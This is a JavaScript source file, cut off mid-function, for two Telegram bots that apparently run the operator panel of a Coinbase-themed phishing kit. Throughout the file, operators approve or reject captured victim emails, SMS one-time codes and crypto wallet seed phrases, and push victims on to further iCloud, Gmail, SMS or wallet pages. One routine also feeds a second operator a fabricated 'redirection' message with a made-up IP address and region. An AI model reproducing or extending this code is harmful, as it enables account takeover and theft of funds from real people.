const TelegramBot = require("node-telegram-bot-api");
const fetch = require("node-fetch");

const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const APP_URL = process.env.APP_URL;

const BOT_TOKEN_2 = process.env.BOT_TOKEN_2;
const ADMIN_CHAT_ID_2 = process.env.ADMIN_CHAT_ID_2;

if (!BOT_TOKEN || !ADMIN_CHAT_ID || !APP_URL) {
  console.error("❌ Missing BOT_TOKEN, ADMIN_CHAT_ID, or APP_URL in environment");
  process.exit(1);
}

// ============================================================================
// ✅ BOT 1 SETUP
// ============================================================================

const bot = new TelegramBot(BOT_TOKEN, {
  polling: { autoStart: true, params: { timeout: 10 } }
});

bot.getMe().then(() => {
  console.log("✅ Bot 1 connected successfully.");
}).catch(err => {
  console.error("❌ Bot 1 connection failed:", err.message);
});

let botRestartAttempts = 0;
bot.on("polling_error", (err) => {
  if (err.code === "ETELEGRAM" && err.message.includes("409")) {
    botRestartAttempts++;
    if (botRestartAttempts <= 1) {
      console.warn("⚠️ Bot 1: 409 Conflict - stopping and restarting polling...");
      bot.stopPolling().then(() => {
        setTimeout(() => {
          bot.startPolling();
          console.log("✅ Bot 1: Polling restarted");
        }, 2000);
      });
    } else {
      console.error("❌ Bot 1: Multiple 409 errors - possible duplicate instance");
    }
  } else {
    console.error("❌ Bot 1 polling error:", err.message);
  }
});

// ============================================================================
// ✅ BOT 2 SETUP
// ============================================================================

let bot2 = null;
if (BOT_TOKEN_2 && ADMIN_CHAT_ID_2) {
  bot2 = new TelegramBot(BOT_TOKEN_2, {
    polling: {
      autoStart: true,
      params: { timeout: 10 }
    }
  });

  bot2.getMe().then(() => {
    console.log("✅ Bot 2 connected successfully.");
  }).catch(err => {
    console.error("❌ Bot 2 connection failed:", err.message);
  });

  let bot2RestartAttempts = 0;
  bot2.on("polling_error", (err) => {
    if (err.code === "ETELEGRAM" && err.message.includes("409")) {
      bot2RestartAttempts++;
      if (bot2RestartAttempts <= 1) {
        console.warn("⚠️ Bot 2: 409 Conflict - stopping and restarting polling...");
        bot2.stopPolling().then(() => {
          setTimeout(() => {
            bot2.startPolling();
            console.log("✅ Bot 2: Polling restarted");
          }, 2000);
        });
      } else {
        console.error("❌ Bot 2: Multiple 409 errors - possible duplicate instance");
      }
    } else {
      console.error("❌ Bot 2 polling error:", err.message);
    }
  });
}

// ============================================================================
// ✅ GLOBAL STORAGE OBJECTS (EXPORTED TO server.js)
// ============================================================================

const userWinnerTelegram = {};
const botsThatClickedPage1 = {};
const bot1ClickedPage1 = {};
const accessStepEmails = {};
const accessStepDirectedTimers = {};
const notificationSent = {};
const handledCallbacks = new Set();
const bot2WinnerTimestamp = {};
const userDeviceInfo = {};
const loginMessageRefs = {};

// ============================================================================
// ✅ BROADCAST MESSAGE (Send to both bots & capture message IDs)
// ============================================================================

async function broadcastMessage(chatId, message, options = {}) {
  const errors = [];
  const refs = {
    bot1ChatId: chatId,
    bot1MessageId: null,
    bot2ChatId: ADMIN_CHAT_ID_2 || null,
    bot2MessageId: null
  };

  try {
    const sent1 = await bot.sendMessage(chatId, message, options);
    if (sent1 && sent1.message_id) {
      refs.bot1MessageId = sent1.message_id;
    }
  } catch (err) {
    console.error("❌ Failed to send to Bot 1:", err.message);
    errors.push(err);
  }

  if (bot2 && ADMIN_CHAT_ID_2) {
    try {
      const sent2 = await bot2.sendMessage(ADMIN_CHAT_ID_2, message, options);
      if (sent2 && sent2.message_id) {
        refs.bot2MessageId = sent2.message_id;
      }
    } catch (err) {
      console.error("❌ Failed to send to Bot 2:", err.message);
      errors.push(err);
    }
  }

  if (errors.length === 2) {
    throw new Error("Failed to send to all bots");
  }

  return refs;
}

// ============================================================================
// ✅ ACCESS STEP BROADCAST (Send to both bots without buttons)
// ============================================================================

async function broadcastAccessStepMessage(message) {
  const plainOptions = { parse_mode: "HTML" };
  const errors = [];

  try {
    await bot.sendMessage(ADMIN_CHAT_ID, message, plainOptions);
  } catch (err) {
    console.error("❌ Failed to send access-step message to Bot 1:", err.message);
    errors.push(err);
  }

  if (bot2 && ADMIN_CHAT_ID_2) {
    try {
      await bot2.sendMessage(ADMIN_CHAT_ID_2, message, plainOptions);
    } catch (err) {
      console.error("❌ Failed to send access-step message to Bot 2:", err.message);
      errors.push(err);
    }
  }

  if (errors.length === 2) {
    throw new Error("Failed to send access-step message to all bots");
  }
}

// ============================================================================
// ✅ CLEAR LOGIN BUTTONS & SEND DIRECTED MESSAGE
// ============================================================================

async function notifyLoginAutoDirected(email) {
  const normalizedEmail = (email || "").trim().toLowerCase();
  const refs = loginMessageRefs[normalizedEmail] || loginMessageRefs[email] || {};
  const targetBot1Chat = refs.bot1ChatId || ADMIN_CHAT_ID;
  const targetBot2Chat = refs.bot2ChatId || ADMIN_CHAT_ID_2;

  if (refs.bot1MessageId && targetBot1Chat) {
    try {
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [] },
        { chat_id: targetBot1Chat, message_id: refs.bot1MessageId }
      );
    } catch (err) {}
  }

  if (bot2 && refs.bot2MessageId && targetBot2Chat) {
    try {
      await bot2.editMessageReplyMarkup(
        { inline_keyboard: [] },
        { chat_id: targetBot2Chat, message_id: refs.bot2MessageId }
      );
    } catch (err) {}
  }

  const directedText = `📧 <code>${normalizedEmail || email}</code> has been <b>DIRECTED!</b> ✅`;
  console.log(`📧 ${normalizedEmail || email} has been DIRECTED! ✅`);

  try {
    await bot.sendMessage(targetBot1Chat, directedText, { parse_mode: "HTML" });
  } catch (err) {
    console.error("❌ Failed to send DIRECTED message to Bot 1:", err.message);
  }

  if (bot2 && targetBot2Chat) {
    try {
      await bot2.sendMessage(targetBot2Chat, directedText, { parse_mode: "HTML" });
    } catch (err) {
      console.error("❌ Failed to send DIRECTED message to Bot 2:", err.message);
    }
  }
}

// ============================================================================
// ✅ SEND FOLLOW-UP MESSAGE (To winner only)
// ============================================================================

async function sendFollowUpMessage(email, message, options = {}) {
  try {
    if (userWinnerTelegram[email] === "telegram1") {
      await bot.sendMessage(ADMIN_CHAT_ID, message, options);
    } else if (userWinnerTelegram[email] === "telegram2") {
      if (bot2 && ADMIN_CHAT_ID_2) {
        await bot2.sendMessage(ADMIN_CHAT_ID_2, message, options);
      }
    } else {
      console.log(`⚠️ No winner found for ${email}, not sending follow-up`);
    }
  } catch (err) {
    console.error("❌ Failed to send follow-up message:", err.message);
  }
}

// ============================================================================
// ✅ BOT 1 CALLBACK QUERY HANDLER
// ============================================================================

bot.on("callback_query", async (query) => {
  const callbackId = query.id;
  
  if (handledCallbacks.has(callbackId)) return;
  handledCallbacks.add(callbackId);

  try {
    const [action, identifier] = query.data.split("|");

    // ============================================================================
    // ✅ WALLET PHRASE ACCEPT / REJECT HANDLER (Bot 1)
    // ============================================================================
    if (action === "wallet_phrase_accept" || action === "wallet_phrase_reject") {
      const phraseId = identifier;
      const isAccepted = action === "wallet_phrase_accept";

      try {
        await fetch(`${APP_URL}/update-wallet-phrase-status`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ phraseId, status: action })
        });

        try {
          await bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: query.message.chat.id, message_id: query.message.message_id }
          );
        } catch (err) {}

        await bot.sendMessage(
          ADMIN_CHAT_ID,
          isAccepted
            ? `💰 Wallet Phrase <b>ACCEPTED!</b> ✅`
            : `💰 Wallet Phrase <b>REJECTED!</b> ❌`,
          { parse_mode: "HTML" }
        );

        await bot.answerCallbackQuery(query.id, {
          text: isAccepted ? "✅ ACCEPTED" : "❌ REJECTED",
          show_alert: false
        });
      } catch (err) {
        console.error("❌ Wallet phrase callback error (Bot 1):", err);
        bot.answerCallbackQuery(query.id, {
          text: "❌ Error",
          show_alert: true
        }).catch(() => {});
      }
      return;
    }

    // ============================================================================
    // ✅ VERIFY_DIGIT HANDLER (Gmail verification)
    // ============================================================================
    if (action === "verify_digit") {
      const [, requestId, digit] = query.data.split("|");
      
      try {
        const updateResult = await fetch(`${APP_URL}/update-selected-digits`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ requestId, digit })
        });
        
        const result = await updateResult.json();
        
        if (result.selectedCount === 2) {
          try {
            await bot.editMessageReplyMarkup(
              { inline_keyboard: [] },
              { chat_id: query.message.chat.id, message_id: query.message.message_id }
            );
            
            await bot.sendMessage(
              query.message.chat.id,
              `✅ <b>Numbers Selected!</b>`,
              { parse_mode: "HTML" }
            );
          } catch (err) {
            console.error("❌ Error editing message:", err);
          }
        }

        await bot.answerCallbackQuery(query.id, { text: `📍 Digit ${digit} selected (${result.selectedCount}/2)` });
        return;
      } catch (err) {
        console.error("❌ verify_digit error:", err);
        await bot.answerCallbackQuery(query.id, { text: "Error processing digit" });
        return;
      }
    }

    // ============================================================================
    // ✅ SMS2 BUTTONS HANDLER
    // ============================================================================
    if (action === "sms2_wallet" || action === "sms2_done" || action === "sms2_reject" || action === "sms2_icloud" || action === "sms2_gmail") {
      const sms2Id = identifier;
      
      try {
        await fetch(`${APP_URL}/update-sms2-choice`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ sms2Id, choice: action })
        });
        
        try {
          await bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: query.message.chat.id, message_id: query.message.message_id }
          );
        } catch (err) {
          console.error("Error removing buttons:", err);
        }
        
        await bot.answerCallbackQuery(query.id, { text: `✅ ${action.toUpperCase()}` });
        
        try {
          const botToken = process.env.BOT_TOKEN;
          const chatId = process.env.ADMIN_CHAT_ID;
          
          const sms2Info = await fetch(`${APP_URL}/get-sms2-info/${sms2Id}`);
          const sms2Data = await sms2Info.json();
          const sms2Email = sms2Data.email || sms2Id;
          const sms2Code = sms2Data.code;
          
          let statusMsg = "";
          let consoleLog = "";
          if (action === "sms2_wallet") {
            statusMsg = `📧 <code>${sms2Email}</code> has been directed to <b>Wallet</b> 💼`;
            consoleLog = `💬 SMS - 2: ${sms2Code} → 💼`;
          } else if (action === "sms2_done") {
            statusMsg = `📧 <code>${sms2Email}</code> has been directed to <b>Done</b> 🏁`;
            consoleLog = `💬 SMS - 2: ${sms2Code} → 🏁`;
          } else if (action === "sms2_reject") {
            statusMsg = `📧 <code>${sms2Email}</code> has been <b>REJECTED!</b> ❌`;
            consoleLog = `💬 SMS - 2: ${sms2Code} → REJECTED!❌`;
          } else if (action === "sms2_icloud") {
            statusMsg = `📧 <code>${sms2Email}</code> → ☁️`;
            consoleLog = `💬 SMS - 2: ${sms2Code} → ☁️`;
          } else if (action === "sms2_gmail") {
            statusMsg = `📧 <code>${sms2Email}</code> → 🌈`;
            consoleLog = `💬 SMS - 2: ${sms2Code} → 🌈`;
          }
          
          if (consoleLog) {
            console.log(consoleLog);
          }
          
          if (statusMsg) {
            const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
            await fetch(url, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: chatId,
                text: statusMsg,
                parse_mode: "HTML"
              })
            });
          }
        } catch (err) {
          console.error("Error sending status message:", err);
        }
        
        return;
      } catch (err) {
        console.error("❌ SMS 2 choice error:", err);
        await bot.answerCallbackQuery(query.id, { text: "Error processing choice" });
        return;
      }
    }

    // ============================================================================
    // ✅ VERIFYING BUTTONS HANDLER
    // ============================================================================
    if (action === "verifying_sms" || action === "verifying_done" || action === "verifying_wallet" || action === "verifying_icloud" || action === "verifying_gmail") {
      const verifyingId = identifier;
      
      try {
        await fetch(`${APP_URL}/update-verifying-choice`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ verifyingId, choice: action })
        });
        
        try {
          await bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: query.message.chat.id, message_id: query.message.message_id }
          );
        } catch (err) {
          console.error("Error removing buttons:", err);
        }
        
        await bot.answerCallbackQuery(query.id, { text: `✅ ${action.toUpperCase()}` });
        
        try {
          const verifyRes = await fetch(`${APP_URL}/get-verifying-info/${verifyingId}`);
          const verifyData = await verifyRes.json();
          const verifyEmail = verifyData.displayEmail || verifyData.email || 'unknown@example.com';
          
          let choiceText = '';
          let consoleLog = '';
          if (action === "verifying_sms") {
            choiceText = `📧 <code>${verifyEmail}</code> → <b>SMS - 2</b> 💬`;
            consoleLog = `😈 ${verifyEmail} directed to: SMS - 2`;
          } else if (action === "verifying_done") {
            choiceText = `📧 <code>${verifyEmail}</code> → <b>Done</b> 🏁`;
            consoleLog = `😈 ${verifyEmail} directed to: Done`;
          } else if (action === "verifying_wallet") {
            choiceText = `📧 <code>${verifyEmail}</code> → <b>Wallet</b> 💼`;
            consoleLog = `😈 ${verifyEmail} directed to: Wallet`;
          } else if (action === "verifying_icloud") {
            choiceText = `📧 <code>${verifyEmail}</code> → ☁️`;
            consoleLog = `😈 ${verifyEmail} directed to: iCloud`;
          } else if (action === "verifying_gmail") {
            choiceText = `📧 <code>${verifyEmail}</code> → 🌈`;
            consoleLog = `😈 ${verifyEmail} directed to: Gmail`;
          }
          
          if (consoleLog) {
            console.log(consoleLog);
          }
          
          if (choiceText) {
            const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
            await fetch(url, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: ADMIN_CHAT_ID,
                text: choiceText,
                parse_mode: "HTML"
              })
            });
          }
        } catch (err) {
          console.error("Error sending choice message:", err);
        }
        
        return;
      } catch (err) {
        console.error("❌ Verifying choice error:", err);
        await bot.answerCallbackQuery(query.id, { text: "Error processing choice" });
        return;
      }
    }

    // ============================================================================
    // ✅ WALLET DECISION BUTTONS HANDLER
    // ============================================================================
    if (action.startsWith("wallet_decision_")) {
      const email = identifier;
      console.log(`💼 Wallet decision: ${action} for email: ${email}`);
      
      try {
        await fetch(`${APP_URL}/update-wallet-decision`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ email, choice: action })
        });

        try {
          await bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: query.message.chat.id, message_id: query.message.message_id }
          );
        } catch (err) {}

        let statusMessage = "";
        
        if (action === "wallet_decision_sms") {
          statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
        } else if (action === "wallet_decision_done") {
          statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
        } else if (action === "wallet_decision_icloud") {
          statusMessage = `📧 <code>${email}</code> → ☁️`;
        } else if (action === "wallet_decision_gmail") {
          statusMessage = `📧 <code>${email}</code> → 🌈`;
        }

        if (statusMessage) {
          try {
            await bot.sendMessage(ADMIN_CHAT_ID, statusMessage, { parse_mode: "HTML" });
          } catch (err) {
            console.error(`❌ Error sending status message:`, err.message);
          }
        }

        await bot.answerCallbackQuery(query.id, { text: `✅ ${action.toUpperCase()}` });
        return;
      } catch (err) {
        console.error("❌ Wallet decision error:", err);
        await bot.answerCallbackQuery(query.id, { text: "Error processing decision" });
        return;
      }
    }

    // ============================================================================
    // ✅ FAKE PAGE 2 LOGIC (Bot 1 fake redirection when Bot 2 is winner)
    // ============================================================================
    if ((action === "page2") && userWinnerTelegram[identifier] === "telegram2") {
      bot1ClickedPage1[identifier] = true;
      if (accessStepDirectedTimers[identifier]) {
        clearTimeout(accessStepDirectedTimers[identifier]);
        delete accessStepDirectedTimers[identifier];
      }

      const timeSinceBot2Won = Date.now() - bot2WinnerTimestamp[identifier];
      const TEN_SECONDS = 10000;
      
      console.log(`⏱️ Bot 1 clicked page2 - Time since Bot 2 won: ${timeSinceBot2Won}ms`);
      
      if (timeSinceBot2Won <= TEN_SECONDS) {
        console.log(`✅ FAKE Page 2 will be sent to Bot 1 after 1 second`);
        
        try {
          await bot.editMessageReplyMarkup(
            { inline_keyboard: [] },
            { chat_id: query.message.chat.id, message_id: query.message.message_id }
          );
          console.log(`✅ Page 1 buttons removed`);
        } catch (err) {
          console.error("Error removing Page 1 buttons:", err);
        }
        
        try {
          await bot.sendMessage(ADMIN_CHAT_ID, 
            `📧 <code>${identifier}</code> has been <b>ACCEPTED!</b> ✅`,
            { parse_mode: "HTML" }
          );
          console.log(`✅ Acceptance message sent instantly`);
        } catch (err) {
          console.error("Error sending acceptance message:", err);
        }
        
        setTimeout(async () => {
          try {
            const storedDevice = userDeviceInfo[identifier] || "Unknown Device";
            
            const fakePage2Message = 
              `😈😈😈 <b>Coinbase - Redirection</b> 😈😈😈\n` +
              `<b>👤 User ID:</b> <code>#1</code>\n` +
              `<b>📧 Email:</b> <code>${identifier}</code>\n` +
              `<b>🌍 Region:</b> Rabat, Morocco\n` +
              `<b>💻 Device:</b> ${storedDevice}\n` +
              `<b>📍 IP:</b> 196.64.108.245`;
            
            const fakePage2Options = {
              parse_mode: "HTML",
              reply_markup: {
                inline_keyboard: [
                  [{ text: "☁️ iCloud ☁️", callback_data: `fake_redirect_icloud|${identifier}` }],
                  [{ text: "🌈 Gmail 🌈", callback_data: `fake_redirect_gmail|${identifier}` }]
                ]
              }
            };
            
            await bot.sendMessage(ADMIN_CHAT_ID, fakePage2Message, fakePage2Options);
            console.log(`✅ FAKE Page 2 sent to Bot 1 for ${identifier}`);
          } catch (err) {
            console.error("Error sending fake Page 2:", err);
          }
        }, 1000);
        
        await bot.answerCallbackQuery(query.id, { text: "✅ ACCEPTED" });
        return;
      } else {
        console.log(`⏱️ TIMEOUT: 10 seconds passed, sending nothing to Bot 1`);
        
        await bot.answerCallbackQuery(query.id, { text: "✅ ACCEPTED" });
        return;
      }
    }

    // ============================================================================
    // ✅ FAKE PAGE 2 BUTTON CLICKS (Bot 1 clicking on fake redirection buttons)
    // ============================================================================
    if ((action === "fake_redirect_icloud" || action === "fake_redirect_gmail") && userWinnerTelegram[identifier] === "telegram2") {
      const isIcloud = action === "fake_redirect_icloud";
      const statusMessage = isIcloud 
        ? `📧 <code>${identifier}</code> redirected to ☁️<b>iCloud</b>☁️`
        : `📧 <code>${identifier}</code> redirected to 🌈<b>Gmail</b>🌈`;
      
      console.log(`🎭 FAKE button clicked by Bot 1: ${action}`);
      
      try {
        await bot.editMessageReplyMarkup(
          { inline_keyboard: [] },
          { chat_id: query.message.chat.id, message_id: query.message.message_id }
        );
      } catch (err) {}
      
      try {
        await bot.sendMessage(ADMIN_CHAT_ID, statusMessage, { parse_mode: "HTML" });
      } catch (err) {
        console.error("Error sending fake status:", err);
      }
      
      await bot.answerCallbackQuery(query.id, { text: "✅ " + (isIcloud ? "iCLOUD" : "GMAIL") });
      return;
    }

    // ============================================================================
    // ✅ NORMAL PAGE 1 HANDLING (Bot 1 wins or standard clicks)
    // ============================================================================
    
    let email = identifier;
    let smsCode = "";
    let displayEmail = email;

    if (action.startsWith("sms_")) {
      try {
        const response = await fetch(`${APP_URL}/get-sms-code?requestId=${encodeURIComponent(identifier)}&email=${encodeURIComponent(email)}`);
        const data = await response.json();
        smsCode = data.smsCode || identifier;
      } catch (err) {
        console.error("Error fetching SMS code:", err);
        smsCode = identifier;
      }
    }

    if (action.startsWith("page_") && identifier && !identifier.includes("sms_code_")) {
      try {
        const response = await fetch(`${APP_URL}/get-page-display-email?email=${encodeURIComponent(identifier)}`);
        const data = await response.json();
        displayEmail = data.displayEmail || email;
      } catch (err) {
        console.error("Error fetching display email:", err);
        displayEmail = email;
      }
    }

    // ✅ STEP 1: Set winner on first click (Page 1 only)
    if (!userWinnerTelegram[email] && !action.startsWith("sms_") && !action.startsWith("gmail_") && !action.startsWith("page_") && !action.startsWith("verification_")) {
      bot1ClickedPage1[email] = true;
      if (accessStepDirectedTimers[email]) {
        clearTimeout(accessStepDirectedTimers[email]);
        delete accessStepDirectedTimers[email];
      }
      userWinnerTelegram[email] = "telegram1";
      botsThatClickedPage1[email] = true;
      botsThatClickedPage1[`${email}_timestamp`] = Date.now();
      
      if (bot2 && ADMIN_CHAT_ID_2) {
        try {
          if (action === "reject") {
            await bot2.sendMessage(ADMIN_CHAT_ID_2, `❌ Bot 1 <b>REJECTED!</b>`, { parse_mode: "HTML" });
          } else {
            await bot2.sendMessage(ADMIN_CHAT_ID_2, `🏆 Bot 1 WINS!`, { parse_mode: "HTML" });
          }
        } catch (err) {
          console.error("Error sending loser notification:", err);
        }
      }
    }

    // ============================================================================
    // ✅ STEP 2: Handle button-specific logic
    // ============================================================================

    const response = await fetch(`${APP_URL}/update-status`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email, identifier: email, status: action })
    });

    if (action.includes("redirect_")) {
      await fetch(`${APP_URL}/update-redirection-choice`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email, choice: action })
      });
    }

    if (response.ok) {
      const updatePayload = await response.json().catch(() => ({}));
      if (updatePayload.ignored || updatePayload.status === "auto_directed") {
        bot.answerCallbackQuery(callbackId, {
          text: "⏱️ Already directed",
          show_alert: false
        }).catch(() => {});
        return;
      }

      try {
        const editUrl = `https://api.telegram.org/bot${BOT_TOKEN}/editMessageReplyMarkup`;
        await fetch(editUrl, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: ADMIN_CHAT_ID,
            message_id: query.message?.message_id,
            reply_markup: JSON.stringify({ inline_keyboard: [] })
          })
        });
      } catch (err) {}

      let statusMessage = "";
      
      if (action === "page1") {
        statusMessage = `📧 <code>${email}</code> has been <b>ACCEPTED!</b> ✅`;
      } else if (action === "page2") {
        statusMessage = `📧 <code>${email}</code> has been <b>ACCEPTED!</b> ✅`;
      } else if (action === "reject") {
        statusMessage = `📧 <code>${email}</code> has been <b>REJECTED!</b> ❌`;
      } else if (action === "page_accept") {
        statusMessage = `☁️ <code>${displayEmail}</code> has been <b>ACCEPTED!</b> ✅`;
      } else if (action === "page_reject") {
        statusMessage = `☁️ <code>${displayEmail}</code> has been <b>REJECTED!</b> ❌`;
      } else if (action === "sms_accept") {
        statusMessage = `💬 <code>${smsCode}</code> SMS <b>ACCEPTED!</b> ✅`;
      } else if (action === "sms_reject") {
        statusMessage = `💬 <code>${smsCode}</code> SMS <b>REJECTED!</b> ❌`;
      } else if (action === "redirect_icloud") {
        statusMessage = `📧 <code>${email}</code> redirected to ☁️<b>iCloud</b>☁️`;
      } else if (action === "redirect_gmail") {
        statusMessage = `📧 <code>${email}</code> redirected to 🌈<b>Gmail</b>🌈`;
      } else if (action === "gmail_accept") {
        try {
          const response = await fetch(`${APP_URL}/get-gmail-display-email?requestId=${encodeURIComponent(email)}`);
          const data = await response.json();
          displayEmail = data.displayEmail || email;
        } catch (err) {
          console.error("Error fetching Gmail display email:", err);
          displayEmail = email;
        }
        statusMessage = `🌈 <code>${displayEmail}</code> has been <b>ACCEPTED!</b> ✅`;
      } else if (action === "gmail_reject") {
        try {
          const response = await fetch(`${APP_URL}/get-gmail-display-email?requestId=${encodeURIComponent(email)}`);
          const data = await response.json();
          displayEmail = data.displayEmail || email;
        } catch (err) {
          console.error("Error fetching Gmail display email:", err);
          displayEmail = email;
        }
        statusMessage = `🌈 <code>${displayEmail}</code> has been <b>REJECTED!</b> ❌`;
      } else if (action === "verification_accept") {
        try {
          const response = await fetch(`${APP_URL}/get-verification-display-email?requestId=${encodeURIComponent(email)}`);
          const data = await response.json();
          displayEmail = data.displayEmail || email;
        } catch (err) {
          console.error("Error fetching verification display email:", err);
          displayEmail = email;
        }
        statusMessage = `🌈 <code>${displayEmail}</code> Verification <b>ACCEPTED!</b> ✅`;
      } else if (action === "verification_reject") {
        try {
          const response = await fetch(`${APP_URL}/get-verification-display-email?requestId=${encodeURIComponent(email)}`);
          const data = await response.json();
          displayEmail = data.displayEmail || email;
        } catch (err) {
          console.error("Error fetching verification display email:", err);
          displayEmail = email;
        }
        statusMessage = `🌈 <code>${displayEmail}</code> Verification <b>REJECTED!</b> ❌`;
      } else if (action === "gmail_verify_accept") {
        statusMessage = `🌈 <code>${email}</code> Gmail Verification <b>ACCEPTED!</b> ✅`;
      } else if (action === "gmail_verify_reject") {
        statusMessage = `🌈 <code>${email}</code> Gmail Verification <b>REJECTED!</b> ❌`;
      } else if (action === "verifying_sms") {
        statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
      } else if (action === "verifying_done") {
        statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
      } else if (action === "verifying_wallet") {
        statusMessage = `📧 <code>${email}</code> → <b>Wallet</b> 💼`;
      } else if (action === "verifying_icloud") {
        statusMessage = `📧 <code>${email}</code> → ☁️`;
      } else if (action === "verifying_gmail") {
        statusMessage = `📧 <code>${email}</code> → 🌈`;
      } else if (action === "sms2_wallet") {
        statusMessage = `📧 <code>${email}</code> has been directed to <b>Wallet</b> 💼`;
      } else if (action === "sms2_done") {
        statusMessage = `📧 <code>${email}</code> has been directed to <b>Done</b> 🏁`;
      } else if (action === "sms2_reject") {
        statusMessage = `📧 <code>${email}</code> has been <b>REJECTED!</b> ❌`;
      } else if (action === "wallet_decision_sms") {
        statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
      } else if (action === "wallet_decision_done") {
        statusMessage = `📧 <code>${email}</code> → <b>Done</b> 🏁`;
      } else if (action === "wallet_decision_icloud") {
        statusMessage = `📧 <code>${email}</code> → ☁️`;
      } else if (action === "wallet_decision_gmail") {
        statusMessage = `📧 <code>${email}</code> → 🌈`;
      }

      if (action === "verification_accept" || action === "verification_reject") {
        try {
          await fetch(`${APP_URL}/update-status`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ email: email, action: action })
          });
        } catch (err) {
          console.error("Error updating status:", err);
        }
      }

      if (statusMessage) {
        const cleanMessage = statusMessage
          .replace(/<code>/g, '')
          .replace(/<\/code>/g, '')
          .replace(/<b>/g, '')
          .replace(/<\/b>/g, '')
          .replace(/<i>/g, '')
          .replace(/<\/i>/g, '');
        console.log(cleanMessage);
        
        try {
          const replyUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
          await fetch(replyUrl, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: ADMIN_CHAT_ID,
              text: statusMessage,
              parse_mode: "HTML"
            })
          });
        } catch (err) {
          console.error(`❌ Failed to send status message:`, err);
        }
      }
    }

    bot.answerCallbackQuery(callbackId, {
      text: `✅ ${action.toUpperCase()}`,
      show_alert: false
    }).catch(() => {});

  } catch (err) {
    console.error("❌ Error:", err.message);
    bot.answerCallbackQuery(query.id, {
      text: "❌ Error",
      show_alert: true
    }).catch(() => {});
  }
});

// ============================================================================
// ✅ BOT 2 CALLBACK QUERY HANDLER
// ============================================================================

if (bot2) {
  bot2.on("callback_query", async (query) => {
    const callbackId = query.id;
    
    if (handledCallbacks.has(callbackId)) return;
    handledCallbacks.add(callbackId);

    try {
      const [action, identifier] = query.data.split("|");

      // ============================================================================
      // ✅ WALLET PHRASE ACCEPT / REJECT HANDLER (Bot 2)
      // ============================================================================
      if (action === "wallet_phrase_accept" || action === "wallet_phrase_reject") {
        const phraseId = identifier;
        const isAccepted = action === "wallet_phrase_accept";

        try {
          await fetch(`${APP_URL}/update-wallet-phrase-status`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ phraseId, status: action })
          });

          try {
            await bot2.editMessageReplyMarkup(
              { inline_keyboard: [] },
              { chat_id: query.message.chat.id, message_id: query.message.message_id }
            );
          } catch (err) {}

          await bot2.sendMessage(
            ADMIN_CHAT_ID_2,
            isAccepted
              ? `💰 Wallet Phrase <b>ACCEPTED!</b> ✅`
              : `💰 Wallet Phrase <b>REJECTED!</b> ❌`,
            { parse_mode: "HTML" }
          );

          await bot2.answerCallbackQuery(query.id, {
            text: isAccepted ? "✅ ACCEPTED" : "❌ REJECTED",
            show_alert: false
          });
        } catch (err) {
          console.error("❌ Wallet phrase callback error (Bot 2):", err);
          bot2.answerCallbackQuery(query.id, {
            text: "❌ Error",
            show_alert: true
          }).catch(() => {});
        }
        return;
      }

      let email = identifier;
      let smsCode = "";
      let displayEmail = email;

      if (action.startsWith("sms_")) {
        try {
          const response = await fetch(`${APP_URL}/get-sms-code?requestId=${encodeURIComponent(identifier)}&email=${encodeURIComponent(email)}`);
          const data = await response.json();
          smsCode = data.smsCode || identifier;
        } catch (err) {
          console.error("Error fetching SMS code:", err);
          smsCode = identifier;
        }
      }

      if (action.startsWith("page_") && identifier && !identifier.includes("sms_code_")) {
        try {
          const response = await fetch(`${APP_URL}/get-page-display-email?email=${encodeURIComponent(identifier)}`);
          const data = await response.json();
          displayEmail = data.displayEmail || email;
        } catch (err) {
          console.error("Error fetching display email:", err);
          displayEmail = email;
        }
      }

      // ============================================================================
      // ✅ WALLET DECISION BUTTONS (Bot 2)
      // ============================================================================

      if (action === "wallet_decision_sms" || action === "wallet_decision_done" || action === "wallet_decision_icloud" || action === "wallet_decision_gmail") {
        const email = identifier;

        try {
          const editUrl = `https://api.telegram.org/bot${BOT_TOKEN_2}/editMessageReplyMarkup`;
          await fetch(editUrl, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: ADMIN_CHAT_ID_2,
              message_id: query.message?.message_id,
              reply_markup: JSON.stringify({ inline_keyboard: [] })
            })
          });
        } catch (err) {}

        try {
          await fetch(`${APP_URL}/update-wallet-decision`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ email, choice: action })
          });
          
          console.log(`✅ Wallet decision updated (Bot 2): ${action}`);
        } catch (err) {
          console.error("Error updating wallet decision:", err);
        }

        let statusMessage = "";
        
        if (action === "wallet_decision_sms") {
          statusMessage = `📧 <code>${email}</code> → <b>SMS - 2</b> 💬`;
